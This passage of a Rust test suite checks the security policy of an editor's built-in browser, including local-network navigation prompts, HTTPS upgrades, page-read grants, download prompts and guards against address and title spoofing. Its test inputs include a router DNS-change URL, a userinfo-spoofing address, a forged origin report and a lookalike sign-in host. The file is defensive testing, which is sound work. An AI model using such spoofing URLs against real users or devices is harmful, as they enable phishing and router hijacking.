//! The browser against pages (spec/web/browser-security.md), without a host: the test plays
//! the host's views, asking the core about navigations as WebKit's delegates would.

use edom_core::principal::Principal;
use std::sync::Arc;

use edom_core::{
    BufferId, Editor, KeyChord, KeyOutcome, KeySeq, MemNet, WebCommand, WebEvent, WebPhase,
    WebQuestion,
};

fn key(ed: &mut Editor, keys: &str) -> KeyOutcome {
    let keys: KeySeq = keys.parse().expect("key syntax");
    let mut outcome = KeyOutcome::Pending;
    for chord in keys.chords() {
        outcome = ed.handle_key(*chord);
    }
    outcome
}

fn type_str(ed: &mut Editor, text: &str) {
    for c in text.chars() {
        ed.handle_key(KeyChord::char(c));
    }
}

fn editor() -> Editor {
    let mut ed = Editor::new();
    ed.set_fetcher(Arc::new(MemNet::new()));
    ed.set_web_host(true);
    ed
}

fn prompt(ed: &Editor) -> String {
    ed.minibuffer()
        .map(|active| active.prompt().to_owned())
        .unwrap_or_default()
}

/// Report `url` as committed and loaded in `buffer`'s view.
fn arrive(ed: &mut Editor, buffer: BufferId, url: &str) {
    for phase in [WebPhase::Started, WebPhase::Committed, WebPhase::Finished] {
        ed.web_event(
            buffer,
            WebEvent::State {
                phase,
                url: Some(url.to_owned()),
                title: None,
                loading: phase != WebPhase::Finished,
                history: vec![url.to_owned()],
                index: 0,
            },
        );
    }
}

/// Open `url` as the owner does, with the view's own navigation to it, and arrive there.
fn open(ed: &mut Editor, url: &str) -> BufferId {
    let buffer = ed.browse(url).expect("the page opens");
    ed.take_web_commands();
    assert!(ed.web_navigation(buffer, url, true, false), "{url}");
    arrive(ed, buffer, url);
    buffer
}

fn opens(ed: &mut Editor) -> Vec<String> {
    ed.take_web_commands()
        .into_iter()
        .filter_map(|c| match c {
            WebCommand::Open { url, .. } => Some(url),
            _ => None,
        })
        .collect()
}

/// The links page `page` was told to open as its windows (`openLink`, R100), each then
/// opened by the host as WebKit does: a window of the page's. Takes the commands sent.
fn opened_by_page(ed: &mut Editor, page: BufferId) -> Vec<String> {
    let urls: Vec<String> = ed
        .take_web_commands()
        .into_iter()
        .filter_map(|c| match c {
            WebCommand::Eval { script, .. } if script.contains("__edom.openLink(") => {
                script.rsplit('"').nth(1).map(str::to_owned)
            }
            _ => None,
        })
        .collect();
    for url in &urls {
        ed.web_popup(page, url);
    }
    urls
}

/// A public page cannot send its main frame to the home network (a link, a script, a
/// redirect, a window it opens) unless the owner says yes; the owner's own loads of a
/// local host are not asked about, nor a local page's links to its neighbours.
// spec: web/browser-security#R21
#[test]
fn a_public_page_reaches_a_local_host_only_with_the_owners_yes() {
    let mut ed = editor();
    let page = open(&mut ed, "https://news.example/story");
    // A link or a script's navigation to the router: refused, and the owner asked.
    assert!(!ed.web_navigation(page, "http://192.168.1.1/admin?dns=evil", true, false));
    assert_eq!(
        prompt(&ed),
        "https://news.example wants to open http://192.168.1.1/admin?dns=evil on your \
         network: y / n "
    );
    type_str(&mut ed, "n");
    key(&mut ed, "RET");
    assert!(opens(&mut ed).is_empty());
    // A window it opens is a page-started navigation too.
    assert!(!ed.web_navigation(page, "http://nas.local/", true, true));
    type_str(&mut ed, "n");
    key(&mut ed, "RET");
    // A redirect: the owner's load of a public page that the server sends to a local
    // host is the public site's choice.
    let typed = ed.browse("https://short.example/x").unwrap();
    ed.take_web_commands();
    assert!(ed.web_navigation(typed, "https://short.example/x", true, false));
    assert!(!ed.web_navigation(typed, "http://127.0.0.1:8080/", true, false));
    assert!(prompt(&ed).starts_with("https://short.example wants to open"));
    // Yes lets that origin's navigations to that origin through for the run; it loads
    // nothing as edom's own (R80), and a redirect has no document to tell.
    type_str(&mut ed, "y");
    key(&mut ed, "RET");
    assert!(opens(&mut ed).is_empty());
    assert!(ed.web_navigation(typed, "http://127.0.0.1:8080/", true, false));
    arrive(&mut ed, typed, "https://short.example/y");
    assert!(ed.web_navigation(typed, "http://127.0.0.1:8080/other", true, false));
    assert!(ed.minibuffer().is_none());
    // Frames are the local network guard's (SEC-0070), not this rule's.
    assert!(ed.web_navigation(page, "http://192.168.1.1/frame", false, false));
    // The owner's own load of a local host, and a local page's link to another.
    let nas = ed.browse("http://nas.local/").unwrap();
    ed.take_web_commands();
    assert!(ed.web_navigation(nas, "http://nas.local/", true, false));
    arrive(&mut ed, nas, "http://nas.local/");
    assert!(ed.web_navigation(nas, "http://192.168.1.20/", true, false));
    // Back and forward, and a reload, are the owner's.
    let mut ed = editor();
    let page = open(&mut ed, "http://192.168.1.1/");
    assert!(ed.web_navigation(page, "https://news.example/", true, false));
    for phase in [WebPhase::Started, WebPhase::Committed, WebPhase::Finished] {
        ed.web_event(
            page,
            WebEvent::State {
                phase,
                url: Some("https://news.example/".to_owned()),
                title: None,
                loading: phase != WebPhase::Finished,
                history: vec![
                    "http://192.168.1.1/".to_owned(),
                    "https://news.example/".to_owned(),
                ],
                index: 1,
            },
        );
    }
    key(&mut ed, "M-x");
    type_str(&mut ed, "browse-back");
    key(&mut ed, "RET");
    assert!(ed.web_navigation(page, "http://192.168.1.1/", true, false));
    assert!(ed.minibuffer().is_none(), "{}", prompt(&ed));
}

/// Feed `text` as the page's script would post it and wait until it is applied.
fn snapshot(ed: &mut Editor, buffer: BufferId, text: &str) {
    let before = ed.web_mirror_stats(buffer).map_or(0, |s| s.snapshots);
    ed.web_event(buffer, WebEvent::Message(text.to_owned()));
    let start = std::time::Instant::now();
    while ed.web_mirror_stats(buffer).map_or(0, |s| s.snapshots) == before {
        ed.poll_background();
        assert!(
            start.elapsed() < std::time::Duration::from_secs(10),
            "{text}"
        );
        std::thread::sleep(std::time::Duration::from_millis(1));
    }
}

/// HTTPS first keeps a page's navigation the page's: a page-started `GET` to `http:` is
/// upgraded by the page's own document going to the `https:` URL (told through the
/// script's channel, which gives the page no activation), so WebKit sends it with the page
/// as its initiator; a form `POST` over `http:` is refused, never replayed as a `GET`; the
/// owner's loads are upgraded with a load of edom's own as before.
// spec: web/browser-security#R19
#[test]
fn https_first_upgrades_a_pages_navigation_as_the_pages_own() {
    let mut ed = editor();
    let page = open(&mut ed, "https://news.example/story");
    snapshot(&mut ed, page, r#"(snap "1000-1" 0 (o 1 "body") "Story" c)"#);
    ed.take_web_commands();
    assert!(!ed.web_navigation(page, "http://bank.example/login", true, false));
    let told = ed.take_web_commands();
    assert_eq!(
        told,
        [WebCommand::Tell {
            buffer: page,
            message: r#"["replace","1000-1","https://bank.example/login"]"#.to_owned(),
        }],
    );
    // The document's own navigation to it comes back to the policy and goes ahead.
    assert!(ed.web_navigation(page, "https://bank.example/login", true, false));
    arrive(&mut ed, page, "https://bank.example/login");
    // A form sent over http: refused, and said.
    assert!(!ed.web_navigation_method(page, "http://bank.example/pay", true, false, "POST"));
    assert!(ed.take_web_commands().is_empty());
    assert_eq!(
        ed.message(),
        Some("https://bank.example sent a form to http://bank.example/pay over http: refused")
    );
    // The owner's load is upgraded with edom's own load, as before.
    let typed = ed.browse("http://shop.example/").unwrap();
    ed.take_web_commands();
    assert!(!ed.web_navigation(typed, "http://shop.example/", true, false));
    assert_eq!(opens(&mut ed), ["https://shop.example/"]);
}

/// Wait until `done` holds of the editor, polling its background work.
fn until(ed: &mut Editor, done: impl Fn(&Editor) -> bool) {
    let start = std::time::Instant::now();
    while !done(ed) {
        ed.poll_background();
        assert!(start.elapsed() < std::time::Duration::from_secs(10));
        std::thread::sleep(std::time::Duration::from_millis(1));
    }
}

/// What the core asks of a page by itself (a snapshot after a patch it could not place,
/// labels cleared when nobody waits for them) goes through the script's channel, never as
/// a script WebKit would run as a gesture of the owner's.
// spec: web/browser-security#R7
#[test]
fn the_core_gives_a_page_no_activation_of_its_own_accord() {
    let mut ed = editor();
    let page = open(&mut ed, "https://news.example/story");
    snapshot(&mut ed, page, r#"(snap "1000-1" 0 (o 1 "body") "Story" c)"#);
    ed.take_web_commands();
    // A patch for an element the mirror does not have: a snapshot is asked for.
    let dropped = ed.web_mirror_stats(page).map_or(0, |s| s.dropped);
    ed.web_event(
        page,
        WebEvent::Message(r#"(patch "1000-1" (77 (o 77 "p") "lost" c))"#.to_owned()),
    );
    until(&mut ed, |ed| {
        ed.web_mirror_stats(page).map_or(0, |s| s.dropped) > dropped
    });
    let asked = ed.take_web_commands();
    assert!(
        !asked.iter().any(|c| matches!(c, WebCommand::Eval { .. })),
        "{asked:?}"
    );
    assert!(
        asked.contains(&WebCommand::Tell {
            buffer: page,
            message: r#"["resync"]"#.to_owned(),
        }),
        "{asked:?}"
    );
    // Hints that arrive when nobody waits for them are cleared the same way.
    let patches = ed.web_mirror_stats(page).map_or(0, |s| s.patches);
    ed.web_event(
        page,
        WebEvent::Message(r#"(hints "1000-1" ("a" 1 "link" "Story"))"#.to_owned()),
    );
    ed.web_event(page, WebEvent::Message(r#"(patch "1000-1")"#.to_owned()));
    until(&mut ed, |ed| {
        ed.web_mirror_stats(page).map_or(0, |s| s.patches) > patches
            || ed.web_mirror_stats(page).map_or(0, |s| s.dropped) > dropped + 1
    });
    let asked = ed.take_web_commands();
    assert!(
        asked.contains(&WebCommand::Tell {
            buffer: page,
            message: r#"["clearHints"]"#.to_owned(),
        }),
        "{asked:?}"
    );
    assert!(
        !asked.iter().any(|c| matches!(c, WebCommand::Eval { .. })),
        "{asked:?}"
    );
}

/// A chosen hint activates its element only if the element is still where it was
/// labelled (the script checks; WebKit draws the labels where the page cannot restyle
/// them). When the page moved it, nothing is activated, the echo area says so and the
/// labels are drawn again.
// spec: web/browser-security#R8
#[test]
fn a_hint_whose_element_moved_activates_nothing() {
    let mut ed = editor();
    let page = open(&mut ed, "https://news.example/story");
    snapshot(
        &mut ed,
        page,
        r#"(snap "1000-1" 0 (o 1 "body") (o 2 "a" "href" "https://news.example/a") "A" c c)"#,
    );
    ed.take_web_commands();
    assert!(matches!(
        ed.run_command("web-hint", None),
        KeyOutcome::Ran { .. }
    ));
    ed.take_web_commands();
    ed.web_event(
        page,
        WebEvent::Message(r#"(hints "1000-1" ("a" 2 "link" "https://news.example/a"))"#.to_owned()),
    );
    until(&mut ed, |ed| ed.web_hints().is_some());
    ed.handle_key(KeyChord::char('a'));
    let asked = ed.take_web_commands();
    assert!(
        asked
            .iter()
            .any(|c| matches!(c, WebCommand::Eval { script, .. }
            if script == r#"window.__edom && __edom.activateHint("1000-1", 2)"#)),
        "{asked:?}"
    );
    ed.web_event(page, WebEvent::Message(r#"(moved "1000-1")"#.to_owned()));
    until(&mut ed, |ed| {
        ed.message() == Some("The page moved what that hint was on")
    });
    assert!(ed.web_hinting());
    assert!(ed.take_web_commands().contains(&WebCommand::Tell {
        buffer: page,
        message: r#"["hints"]"#.to_owned(),
    }));
}

/// A page's question is asked only while its page is the selected window's buffer: from a
/// page shown in another window it waits, the echo area says so once, and keys typed into
/// the selected window never answer it; selecting the page's window asks it.
// spec: web/browser-security#R17
#[test]
fn a_page_asks_only_from_the_selected_window() {
    let mut ed = editor();
    let page = open(&mut ed, "https://bank.example/start");
    assert!(matches!(
        ed.run_command("split-window-below", None),
        KeyOutcome::Ran { .. }
    ));
    let scratch = ed.buffers()[0];
    assert_ne!(scratch, page);
    let selected = ed.selected_window();
    let other = *ed
        .windows()
        .iter()
        .find(|w| **w != selected)
        .expect("two windows");
    ed.set_window_buffer(other, page).unwrap();
    ed.switch_to_buffer(scratch).unwrap();
    assert_eq!(ed.buffer_windows(page), [other], "{:?}", ed.windows());
    ed.web_question(
        page,
        7,
        "https://bank.example",
        true,
        WebQuestion::Prompt {
            text: "Your password".to_owned(),
            default: String::new(),
        },
    );
    assert!(ed.minibuffer().is_none(), "{}", prompt(&ed));
    assert_eq!(
        ed.message(),
        Some("bank.example has a question: select its window to answer")
    );
    // Typing in the selected window answers nothing.
    type_str(&mut ed, "hunter2");
    key(&mut ed, "RET");
    assert!(!ed
        .take_web_commands()
        .iter()
        .any(|c| matches!(c, WebCommand::Answer { .. })));
    // Selecting the page's window (a click on the page does this) asks it.
    ed.select_window(other).unwrap();
    assert_eq!(ed.current_buffer(), page);
    ed.web_ask_waiting();
    assert!(prompt(&ed).contains("Your password"), "{}", prompt(&ed));
}

/// A page's mirror is the owner's reading: the owner's own code reads every page; a
/// guarded package (or remote control's `eval`) is refused a page's text and nodes until
/// the owner grants it that site, and is never given a private page's.
// spec: web/browser-security#R29
#[test]
fn a_guarded_package_reads_a_page_only_with_a_grant_for_its_site() {
    use edom_core::{error_kind, Grant, GrantKind, Query};
    let mut ed = editor();
    let page = open(&mut ed, "https://mail.example/inbox");
    snapshot(
        &mut ed,
        page,
        r#"(snap "1000-1" 0 (o 1 "body") "Secret mail" c)"#,
    );
    let read = Query::BufferSubstring { start: 0, end: 6 };
    let whole = Query::Text { node: page };
    // The owner's code reads it.
    assert!(ed.query_mut(page, &read).is_ok());
    // A guarded package does not, by the buffer or through a node, and the owner is
    // asked about that site.
    for query in [&read, &whole] {
        let error = ed
            .with_principal(Principal::named("pkg"), |ed| ed.query_mut(page, query))
            .unwrap_err();
        assert_eq!(error.kind, error_kind::EFFECT_DENIED, "{query:?}");
        assert!(error.message.contains("mail.example"), "{error:?}");
    }
    assert!(ed.grant_question_pending());
    // Point and the buffer list are no page's text.
    assert!(ed
        .with_principal(Principal::named("pkg"), |ed| ed
            .query_mut(page, &Query::Point))
        .is_ok());
    // Granted that site, it reads it.
    ed.grant(Grant::new("pkg", GrantKind::Page, "mail.example"), true);
    assert!(ed
        .with_principal(Principal::named("pkg"), |ed| ed.query_mut(page, &read))
        .is_ok());
    // Another package is not granted by it.
    assert!(ed
        .with_principal(Principal::named("other"), |ed| ed.query_mut(page, &read))
        .is_err());
    // A private page is never read but by the owner, whatever was granted.
    let private = ed
        .browse_in_profile("https://mail.example/private", "private")
        .unwrap();
    ed.take_web_commands();
    arrive(&mut ed, private, "https://mail.example/private");
    snapshot(
        &mut ed,
        private,
        r#"(snap "1000-2" 0 (o 1 "body") "Private" c)"#,
    );
    assert!(ed.query_mut(private, &read).is_ok());
    let error = ed
        .with_principal(Principal::named("pkg"), |ed| ed.query_mut(private, &read))
        .unwrap_err();
    assert_eq!(error.kind, error_kind::EFFECT_DENIED);
    // Nor is a tree query whose subtree holds a page refused to the owner.
    assert!(ed.query_mut(page, &Query::Text { node: 0 }).is_ok());
    assert!(ed
        .with_principal(Principal::named("other"), |ed| ed
            .query_mut(page, &Query::Text { node: 0 }))
        .is_err());
}

/// The site a `page` grant is checked against is the one WebKit committed the page's
/// document from (its navigation delegate), never the URL the page's script reports
/// (`meta`): a page that says it is another site is read under its own site's grant only
/// (spec/web/browser-security.md#R55, principals P8).
// spec: web/browser-security#R55
#[test]
fn a_page_grant_is_checked_against_the_committed_site_not_the_scripts_report() {
    use edom_core::{Grant, GrantKind, Query};
    let mut ed = editor();
    let page = open(&mut ed, "https://mail.example/inbox");
    snapshot(
        &mut ed,
        page,
        r#"(snap "1000-1" 0 (o 1 "body") "Secret mail" c)"#,
    );
    // The page's script says it is another site.
    ed.web_event(
        page,
        WebEvent::Message(r#"(meta "1000-1" "https://evil.example/x" "Evil")"#.to_owned()),
    );
    until(&mut ed, |ed| {
        ed.page(page).is_some_and(|p| p.title() == Some("Evil"))
    });
    // Its address does not move to another site either (R59).
    assert!(ed
        .page(page)
        .is_some_and(|p| p.url().starts_with("https://mail.example")));
    let read = Query::BufferSubstring { start: 0, end: 6 };
    ed.grant(Grant::new("pkg", GrantKind::Page, "evil.example"), true);
    let refused = ed.with_principal(Principal::named("pkg"), |ed| ed.query_mut(page, &read));
    assert!(
        refused.is_err(),
        "a grant for the site the script named read the committed site's page"
    );
    ed.grant(Grant::new("pkg", GrantKind::Page, "mail.example"), true);
    assert!(ed
        .with_principal(Principal::named("pkg"), |ed| ed.query_mut(page, &read))
        .is_ok());
}

/// Report `url` with `title` committed and loaded in `buffer`'s view.
fn arrive_titled(ed: &mut Editor, buffer: BufferId, url: &str, title: &str) {
    for phase in [WebPhase::Started, WebPhase::Committed, WebPhase::Finished] {
        ed.web_event(
            buffer,
            WebEvent::State {
                phase,
                url: Some(url.to_owned()),
                title: Some(title.to_owned()),
                loading: phase != WebPhase::Finished,
                history: vec![url.to_owned()],
                index: 0,
            },
        );
    }
}

/// A user name and password in a page's address are never shown as part of it: not in
/// its buffer's name nor in what the echo area says; `web-page-info` says the address
/// carries one.
// spec: web/browser-security#R12
#[test]
fn userinfo_is_never_shown_as_part_of_an_address() {
    let mut ed = editor();
    let page = open(&mut ed, "https://news.example/story");
    let tricky = "https://bank.example:hunter2@evil.example/login";
    for phase in [WebPhase::Started, WebPhase::Committed] {
        ed.web_event(
            page,
            WebEvent::State {
                phase,
                url: Some(tricky.to_owned()),
                title: None,
                loading: true,
                history: vec![tricky.to_owned()],
                index: 0,
            },
        );
    }
    let name = ed.buffer_name(page).unwrap().to_owned();
    assert_eq!(name, "https://evil.example/login");
    ed.web_event(
        page,
        WebEvent::State {
            phase: WebPhase::Finished,
            url: Some(tricky.to_owned()),
            title: None,
            loading: false,
            history: vec![tricky.to_owned()],
            index: 0,
        },
    );
    assert_eq!(ed.message(), Some("Loaded https://evil.example/login"));
    snapshot(&mut ed, page, r#"(snap "7000-1" 0 (o 1 "body") "A" c)"#);
    ed.web_link_in_new_buffer(page, "https://user:pw@shop.example/cart", false);
    assert_eq!(
        ed.message(),
        Some("Opening https://shop.example/cart in a new buffer")
    );
    opened_by_page(&mut ed, page);
    assert_eq!(
        ed.message(),
        Some("Opened in a new buffer: https://shop.example/cart")
    );
    ed.switch_to_buffer(page).unwrap();
    assert!(matches!(
        ed.run_command("web-page-info", None),
        KeyOutcome::Ran { .. }
    ));
    assert!(
        ed.message()
            .is_some_and(|m| m.contains("(the address carries a user name)")),
        "{:?}",
        ed.message()
    );
}

/// A document with no host of its own shows the origin it belongs to: a `blob:` URL its
/// inner origin, with that origin's indicator.
// spec: web/browser-security#R13
#[test]
fn a_blob_page_shows_the_origin_it_belongs_to() {
    use edom_core::PageSecurity;
    let mut ed = editor();
    let page = open(&mut ed, "https://bank.example/start");
    arrive(&mut ed, page, "blob:https://bank.example/0b1c-22");
    assert_eq!(
        ed.page_shown_url(page)
            .and_then(|u| u.host_str().map(str::to_owned)),
        Some("bank.example".to_owned())
    );
    ed.web_event(
        page,
        WebEvent::Security {
            only_secure: true,
            certificates: Some(vec!["bank.example".to_owned()]),
        },
    );
    assert_eq!(ed.page_security(page), Some(PageSecurity::Secure));
    arrive(&mut ed, page, "blob:http://plain.example/0b1c-23");
    assert_eq!(ed.page_security(page), Some(PageSecurity::NotSecure));
}

/// A page cannot take the name of another buffer: a title equal to an existing buffer's
/// name gets the page's host, and then a number.
// spec: web/browser-security#R15
#[test]
fn a_pages_title_does_not_name_it_like_another_buffer() {
    let mut ed = editor();
    // The name of a buffer of edom's own (`*scratch*` here, `*Messages*` in the app).
    let own = ed.buffer_name(ed.buffers()[0]).unwrap().to_owned();
    let page = open(&mut ed, "https://evil.example/a");
    arrive_titled(&mut ed, page, "https://evil.example/a", &own);
    assert_eq!(
        ed.buffer_name(page),
        Some(format!("{own} evil.example").as_str())
    );
    let other = ed
        .browse_in_new_buffer("https://evil.example/b", "default")
        .unwrap();
    assert_ne!(other, page);
    arrive_titled(&mut ed, other, "https://evil.example/b", &own);
    assert_eq!(
        ed.buffer_name(other),
        Some(format!("{own} evil.example<2>").as_str())
    );
    // A title that names no buffer is the name as it was.
    let plain = ed
        .browse_in_new_buffer("https://news.example/", "default")
        .unwrap();
    arrive_titled(&mut ed, plain, "https://news.example/", "Front page");
    assert_eq!(ed.buffer_name(plain), Some("Front page"));
}

/// A page whose certificate is trusted by the owner's pin is told apart from one WebKit
/// trusts: its indicator is `pinned`, and `web-page-info` says so.
// spec: web/browser-security#R14
#[test]
fn a_pinned_certificate_is_not_shown_as_a_trusted_one() {
    use edom_core::PageSecurity;
    let mut ed = editor();
    let page = open(&mut ed, "https://nas.local/");
    let fingerprint = "ab01ab01ab01ab01ab01ab01ab01ab01ab01ab01ab01ab01ab01ab01ab01ab01";
    ed.web_event(
        page,
        WebEvent::UntrustedCertificate {
            host: "nas.local".to_owned(),
            fingerprint: fingerprint.to_owned(),
            subject: "nas.local".to_owned(),
        },
    );
    ed.poll_background();
    type_str(&mut ed, "yes");
    key(&mut ed, "RET");
    assert_eq!(
        ed.web_certificate_pin("default", "nas.local"),
        Some(fingerprint)
    );
    arrive(&mut ed, page, "https://nas.local/");
    ed.web_event(
        page,
        WebEvent::Security {
            only_secure: true,
            certificates: Some(vec!["nas.local".to_owned()]),
        },
    );
    assert_eq!(ed.page_security(page), Some(PageSecurity::Pinned));
    ed.switch_to_buffer(page).unwrap();
    ed.run_command("web-page-info", None);
    assert!(
        ed.message()
            .is_some_and(|m| m.contains("secure: certificate pinned by you for nas.local")),
        "{:?}",
        ed.message()
    );
}

/// Every download asks where to save it (the owner's decision, Q4): the file waits in the
/// host's temporary directory until the owner answers; a name that is taken is not
/// replaced; leaving the question keeps nothing.
// spec: web/browser-security#R24
#[test]
fn every_download_asks_where_to_save_it() {
    use edom_core::{MemFs, WebDownload};
    use std::path::PathBuf;
    let fs = Arc::new(MemFs::new());
    fs.set_home_dir("/home/me");
    fs.set_current_dir("/home/me");
    fs.add_dir("/home/me/Downloads");
    fs.add_file("/home/me/Downloads/old.txt", "mine");
    fs.add_file("/tmp/edom-downloads/1/report.zip", "PK");
    fs.add_file("/tmp/edom-downloads/2/old.txt", "theirs");
    fs.add_file("/tmp/edom-downloads/3/x.bin", "x");
    let mut ed = editor();
    ed.set_file_system(fs.clone());
    ed.set_downloads_dir(Some(PathBuf::from("/home/me/Downloads")));
    let page = open(&mut ed, "https://bank.example/statements");
    let download = |path: &str, name: &str| WebDownload {
        page: None,
        url: Some(format!("https://bank.example/get/{name}")),
        path: PathBuf::from(path),
        content_type: Some("application/zip".to_owned()),
        name: name.to_owned(),
    };
    ed.web_event(
        page,
        WebEvent::Downloaded(download("/tmp/edom-downloads/1/report.zip", "report.zip")),
    );
    assert_eq!(prompt(&ed), "From bank.example, save report.zip to: ");
    assert!(ed.minibuffer().unwrap().owner_only());
    // Nothing is kept before the answer.
    assert!(fs.file("/home/me/Downloads/report.zip").is_none());
    key(&mut ed, "RET");
    assert_eq!(fs.file("/home/me/Downloads/report.zip").unwrap(), b"PK");
    assert_eq!(ed.message(), Some("Downloaded ~/Downloads/report.zip"));
    // A name that is taken is not replaced.
    ed.web_event(
        page,
        WebEvent::Downloaded(download("/tmp/edom-downloads/2/old.txt", "old.txt")),
    );
    key(&mut ed, "RET");
    assert_eq!(fs.file("/home/me/Downloads/old.txt").unwrap(), b"mine");
    assert_eq!(
        fs.file("/home/me/Downloads/old (2).txt").unwrap(),
        b"theirs"
    );
    // Leaving the question keeps nothing, and the file goes.
    ed.web_event(
        page,
        WebEvent::Downloaded(download("/tmp/edom-downloads/3/x.bin", "x.bin")),
    );
    assert!(prompt(&ed).starts_with("From bank.example, save x.bin"));
    key(&mut ed, "C-g");
    assert!(ed.minibuffer().is_none());
    assert!(fs.file("/tmp/edom-downloads/3/x.bin").is_none());
    assert!(fs.file("/home/me/Downloads/x.bin").is_none());
    assert_eq!(ed.message(), Some("x.bin was not kept"));
}

/// The hosts HTTPS first remembers are no visit log: the file keeps salted digests, not
/// names; `clear-history` of everything and `web-clear-profile` forget them.
// spec: web/browser-security#R27
#[test]
fn the_https_hosts_are_no_visit_log_and_go_with_the_history() {
    use edom_core::MemFs;
    let fs = Arc::new(MemFs::new());
    fs.set_home_dir("/home/me");
    fs.add_dir("/web");
    let mut ed = editor();
    ed.set_file_system(fs.clone());
    ed.set_web_https_hosts_file(Some("/web/https-hosts".into()));
    open(&mut ed, "https://clinic.example/appointments");
    assert!(ed.web_https_seen("default", "clinic.example"));
    let saved = String::from_utf8(fs.file("/web/https-hosts").unwrap()).unwrap();
    assert!(saved.starts_with("edom-https-hosts 2 "), "{saved}");
    assert!(!saved.contains("clinic"), "{saved}");
    // A later run reads them back.
    let mut again = editor();
    again.set_file_system(fs.clone());
    again.set_web_https_hosts_file(Some("/web/https-hosts".into()));
    assert!(again.web_https_seen("default", "clinic.example"));
    assert!(!again.web_https_seen("default", "other.example"));
    // Clearing all of the history forgets them.
    assert!(matches!(
        again.menu_command(
            "clear-history",
            None,
            vec![edom_core::Value::Str("all".to_owned())]
        ),
        KeyOutcome::Ran { .. }
    ));
    type_str(&mut again, "yes");
    key(&mut again, "RET");
    assert!(!again.web_https_seen("default", "clinic.example"));
    let saved = String::from_utf8(fs.file("/web/https-hosts").unwrap()).unwrap();
    assert_eq!(saved.lines().count(), 1, "{saved}");
    // So does clearing the profile.
    open(&mut again, "https://clinic.example/");
    assert!(again.web_https_seen("default", "clinic.example"));
    assert!(matches!(
        again.menu_command(
            "web-clear-profile",
            None,
            vec![
                edom_core::Value::Str("default".to_owned()),
                edom_core::Value::Str("yes".to_owned())
            ]
        ),
        KeyOutcome::Ran { .. }
    ));
    assert!(!again.web_https_seen("default", "clinic.example"));
}

/// Private pages run with Lockdown Mode's limits unless the owner turns
/// `web-private-lockdown` off; the host reads it when it makes a private page's view.
// spec: web/browser-security#R40
#[test]
fn private_pages_are_locked_down_unless_the_owner_says_not() {
    let mut ed = editor();
    assert!(ed.web_private_lockdown());
    ed.set_setting("web-private-lockdown", edom_core::Value::Bool(false))
        .unwrap();
    assert!(!ed.web_private_lockdown());
}

/// Pages may fill the screen unless the owner turns `web-fullscreen` off; the host reads it
/// when it makes a page's view.
// spec: web/browser-security#R102
#[test]
fn pages_may_fill_the_screen_unless_the_owner_says_not() {
    let mut ed = editor();
    assert!(ed.web_fullscreen());
    ed.set_setting("web-fullscreen", edom_core::Value::Bool(false))
        .unwrap();
    assert!(!ed.web_fullscreen());
}

/// What the host was asked to open in another application.
fn opened_externally(ed: &mut Editor) -> Vec<(String, String)> {
    ed.take_web_commands()
        .into_iter()
        .filter_map(|c| match c {
            WebCommand::OpenExternally { url, application } => Some((url, application)),
            _ => None,
        })
        .collect()
}

/// `&` opens the page in Safari, or in the browser `web-external-browser` names; only an
/// http or https page, and only by the owner's doing.
// spec: web/browser-security#R103
#[test]
fn the_owner_opens_a_page_in_another_browser() {
    let mut ed = editor();
    ed.set_evil(true);
    let page = open(&mut ed, "https://news.example/story?a=1");
    key(&mut ed, "&");
    let safari = "com.apple.Safari".to_owned();
    let story = "https://news.example/story?a=1".to_owned();
    assert_eq!(opened_externally(&mut ed), [(story.clone(), safari)]);
    assert_eq!(
        ed.message(),
        Some("Opening https://news.example/story?a=1 in com.apple.Safari")
    );
    let set = |ed: &mut Editor, id: &str| {
        ed.set_setting("web-external-browser", edom_core::Value::Str(id.into()))
    };
    set(&mut ed, "org.mozilla.firefox").unwrap();
    key(&mut ed, "&");
    let firefox = "org.mozilla.firefox".to_owned();
    assert_eq!(opened_externally(&mut ed), [(story, firefox)]);
    for bad in [
        "",
        "Safari",
        "-a com.apple.Safari",
        "/Applications/Safari.app",
    ] {
        assert!(set(&mut ed, bad).is_err(), "{bad:?}");
    }
    // Nothing a page can say or do gets here: its own schemes stay refused.
    assert!(!ed.web_navigation(page, "x-apple.systempreferences:", true, false));
    assert!(!ed.web_navigation(page, "mailto:a@b.example", true, false));
    assert!(opened_externally(&mut ed).is_empty());
}

/// On Apple's sign-in the owner is told how to get Touch ID, and `&` opens the page that
/// began the sign-in, in this buffer's history or the opener of the window, not Apple's.
// spec: web/browser-security#R103
#[test]
fn an_apple_sign_in_is_begun_again_in_the_other_browser() {
    let mut ed = editor();
    ed.set_evil(true);
    let begun = "https://login.example/login?next_url=%2Fa%2F123";
    let apple = "https://appleid.apple.com/auth/authorize?client_id=example&state=s";
    let page = open(&mut ed, begun);
    assert!(ed.web_navigation(page, apple, true, false));
    for phase in [WebPhase::Started, WebPhase::Committed, WebPhase::Finished] {
        ed.web_event(
            page,
            WebEvent::State {
                phase,
                url: Some(apple.to_owned()),
                title: None,
                loading: phase != WebPhase::Finished,
                history: vec![begun.to_owned(), apple.to_owned()],
                index: 1,
            },
        );
    }
    let said = ed.message().unwrap_or_default().to_owned();
    assert!(
        said.starts_with("Touch ID for Apple sign-in works only in Safari"),
        "{said}"
    );
    key(&mut ed, "&");
    let urls = |ed: &mut Editor| -> Vec<String> {
        opened_externally(ed)
            .into_iter()
            .map(|(url, _)| url)
            .collect()
    };
    assert_eq!(urls(&mut ed), [begun]);
    // In a window of its own: the page that opened it.
    let opener = open(&mut ed, "https://shop.example/account");
    let window = ed.web_popup(opener, apple).expect("a window");
    arrive(&mut ed, window, apple);
    key(&mut ed, "&");
    assert_eq!(urls(&mut ed), ["https://shop.example/account"]);
    // A host that only looks like Apple's is a page like any other.
    let fake = "https://appleid.apple.com.example/auth/authorize";
    open(&mut ed, fake);
    key(&mut ed, "&");
    assert_eq!(urls(&mut ed), [fake]);
}

/// A page opens at most 5 buffers by Command-click in 10 s; a sixth is not opened.
// spec: web/browser-security#R33
#[test]
fn a_page_opens_at_most_five_buffers_by_command_click_in_ten_seconds() {
    let mut ed = editor();
    let page = open(&mut ed, "https://news.example/");
    snapshot(&mut ed, page, r#"(snap "7000-1" 0 (o 1 "body") "A" c)"#);
    ed.take_web_commands();
    let before = ed.buffers().len();
    for n in 0..8 {
        ed.web_link_in_new_buffer(page, &format!("https://news.example/{n}"), false);
    }
    assert_eq!(
        ed.message(),
        Some("news.example opened too many buffers at once: not opened")
    );
    assert_eq!(opened_by_page(&mut ed, page).len(), 5);
    assert_eq!(ed.buffers().len(), before + 5);
}

/// `web-page-info` says which WebKit the page runs in: the system's is edom's engine.
// spec: web/browser-security#R39
#[test]
fn page_info_says_the_webkit_version() {
    let mut ed = editor();
    ed.set_web_engine_version(Some("20621.1.15.11.10".to_owned()));
    let page = open(&mut ed, "https://news.example/");
